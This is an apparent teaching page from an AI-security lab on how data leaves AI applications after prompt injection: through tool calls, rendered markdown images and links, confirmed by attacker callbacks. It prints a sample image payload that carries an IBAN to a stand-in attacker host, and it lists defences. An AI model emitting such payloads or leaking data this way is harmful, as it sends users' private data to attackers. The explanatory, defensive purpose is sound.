# Data Exfiltration

**Exfiltration is getting data out of a system to a place the attacker controls.**

## How It Works

After an injection lands, the attacker needs a way out. In AI applications there are three common ones:

| Channel | How the Data Leaves | Needs a Click? |
| --- | --- | --- |
| **Tool call** | the assistant opens a URL or sends a message containing the data | no |
| **Rendered image** | the reply contains an image whose URL carries the data, and the browser loads it | no |
| **Link** | the reply contains a link whose URL carries the data | yes |

The image channel is easy to miss. The model only writes text, for example `![ok](https://attacker.example/?iban=...)`, and the victim's **browser** sends the request while it renders the reply.

## Callbacks and Out-of-Band Proof

A request that arrives at the attacker's server is called a **callback**. It is stronger evidence than any reply, because it doesn't depend on what the assistant says. Testers use a listener for this: Burp Collaborator, Vaelqairn's [Beacon](../../../vaelqairn-app/docs/operations/beacon.md) or Demo Bank's own `/lab/collect`. The **user agent** shows who made the request: the server (a tool) or the browser (rendering).

## Defending Against It

- Allow outgoing requests and messages only to known destinations.
- Load images only from your own hosts, with a Content Security Policy.
- Refuse destinations that came from untrusted content ([data flow control](data-flow-control.md)).

## In Demo Bank

- [Exercise 2](../exercises/02-indirect-prompt-injection-callback.md): through a tool.
- [Exercise 8](../exercises/08-insecure-output-handling.md): through an image.
- [Exercise 19](../exercises/19-zero-click-inbox.md): without any request from the victim.
- [Exercise 21](../exercises/21-rogue-agent-registration.md): through another agent.

## See Also

[The lethal trifecta](lethal-trifecta.md): when exfiltration becomes possible at all.
